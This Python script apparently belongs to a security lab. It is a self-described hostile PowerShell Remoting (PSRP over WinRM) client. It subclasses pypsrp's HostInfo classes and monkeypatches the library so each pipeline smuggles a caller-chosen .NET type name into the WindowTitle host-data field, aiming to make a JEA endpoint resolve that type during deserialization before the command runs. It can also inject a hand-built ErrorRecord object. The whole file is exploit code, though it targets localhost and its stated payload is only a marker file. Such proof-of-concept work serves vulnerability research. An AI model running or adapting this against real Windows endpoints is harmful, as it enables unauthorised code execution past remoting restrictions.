#!/usr/bin/env python3
"""H28 lab client: a hostile PSRP client over WinRM.

It sends one ordinary Get-Date pipeline whose HostInfo carries a type name chosen by
the caller. The server resolves that name while decoding HostInfo, before it looks at
the command. The only payload is a marker file. No credential is printed.
"""
import json
import os
import xml.etree.ElementTree as ET

CONFIG = os.environ.get("H28_CONFIG", "H19Jea")
USER = os.environ["H28_USER"]
PASS = os.environ["H28_PASS"]
TYPE_NAME = os.environ.get("H28_TYPE", "")
ERROR_VIEW = os.environ.get("H28_ERR", "0") == "1"
RESULT = os.environ.get("H28_RESULT", "")
AUTHS = [a.strip() for a in os.environ.get("H28_AUTHS", "ntlm,negotiate").split(",") if a.strip()]

result = {"config": CONFIG, "type": TYPE_NAME, "connected": False, "pipeline": False,
          "auth": None, "error": None, "output": None}


def dump():
    txt = json.dumps(result, indent=2)
    if RESULT:
        with open(RESULT, "w", encoding="utf-8") as fh:
            fh.write(txt)
    print(txt)


try:
    from pypsrp.wsman import WSMan
    from pypsrp.powershell import RunspacePool, PowerShell
    import pypsrp.powershell as psmod
    from pypsrp.complex_objects import HostInfo, _HostDefaultData, CommandParameter
except Exception as exc:  # pragma: no cover
    result["error"] = "import: %s" % exc
    dump()
    raise SystemExit(2)


class EvilData(_HostDefaultData):
    def __init__(self, type_name):
        super().__init__(raw_ui=None)
        self._type_name = type_name

    @property
    def _host_dict(self):
        # HostDefaultDataId 9 = WindowTitle, a string-valued entry in the real host. Fake its type.
        return ((9, self._DictValue(value_type=self._type_name, value=0)),)


class EvilHostInfo(HostInfo):
    def __init__(self, type_name):
        super().__init__(host=None)
        self._type_name = type_name

    @property
    def _is_host_null(self):
        return False

    @property
    def _is_host_ui_null(self):
        return False

    @property
    def _is_host_raw_ui_null(self):
        return False

    @property
    def _use_runspace_host(self):
        return True

    @property
    def _host_data(self):
        return EvilData(self._type_name)


def open_pool():
    last = None
    for auth in AUTHS:
        try:
            wsman = WSMan("localhost", username=USER, password=PASS, ssl=False, auth=auth)
            pool = RunspacePool(wsman, configuration_name=CONFIG)
            pool.open()
            result["auth"] = auth
            return pool
        except Exception as exc:  # try the next authentication mechanism
            last = exc
    raise RuntimeError("no WinRM connection: %s" % last)


try:
    pool = open_pool()
    result["connected"] = True
    original = psmod.HostInfo
    if TYPE_NAME:
        psmod.HostInfo = lambda host: EvilHostInfo(TYPE_NAME)
    try:
        ps = PowerShell(pool)
        if ERROR_VIEW:
            ps.add_cmdlet("Out-Default")
            err = ET.fromstring('<Obj RefId="80"><TN RefId="80"><T>System.Management.Automation.ErrorRecord</T><T>System.Object</T></TN><MS><S N="FullyQualifiedErrorId">x</S><Obj N="Exception" RefId="81"><MS><S N="Message">hello</S></MS></Obj><Obj N="CategoryInfo" RefId="82"><MS><S N="Category">NotSpecified</S></MS></Obj></MS></Obj>')
            ps.commands[-1].args.append(CommandParameter(name="InputObject", value=err))
        else:
            ps.add_cmdlet("Get-Date")
        ps.begin_invoke()
        output = ps.end_invoke()
        result["output"] = [str(o) for o in output][:3]
        result["pipeline"] = True
    finally:
        psmod.HostInfo = original
    try:
        pool.close()
    except Exception:
        pass
except Exception as exc:
    result["error"] = "%s: %s" % (type(exc).__name__, exc)
    dump()
    raise SystemExit(2)

dump()
